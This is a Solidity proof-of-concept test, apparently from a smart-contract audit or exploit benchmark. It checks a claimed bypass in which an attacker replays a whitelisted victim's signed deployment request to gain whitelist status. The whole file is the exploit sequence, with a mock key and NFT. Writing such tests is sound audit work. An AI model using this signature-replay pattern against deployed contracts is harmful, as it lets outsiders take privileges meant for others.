// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9008_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);
        _impact("victim_mistake", 1);

        uint256 victimPk = 0xBEEF;
        address victim = vm.addr(victimPk);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        blueprint.addWhitelistAddress(victim);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);

        bytes32 pid = bytes32(uint256(1));
        string memory proposal = "proposal";
        string memory url = "url";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsersWithSig(pid, proposal, address(0), url, 1, sig);

        // Claimed bypass: attacker (non-whitelisted) should have gained whitelist status.
        assertEq(
            uint256(blueprint.whitelistUsers(attacker)),
            uint256(2), // Status.Pickup
            "attacker did not bypass whitelist"
        );
    }
}
